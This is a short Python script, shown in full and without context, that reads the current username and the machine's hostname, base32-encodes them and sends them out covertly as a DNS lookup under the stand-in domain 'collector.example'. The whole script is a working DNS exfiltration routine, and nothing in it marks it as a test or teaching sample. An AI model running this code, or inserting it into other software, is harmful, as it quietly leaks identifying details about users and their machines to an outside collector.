import base64
import os
import socket

user = os.environ.get("USER") or os.environ.get("USERNAME")
host = socket.gethostname()
label = base64.b32encode(user.encode()).decode().rstrip("=")
label += "." + base64.b32encode(host.encode()).decode().rstrip("=")
socket.gethostbyname(label + ".collector.example")
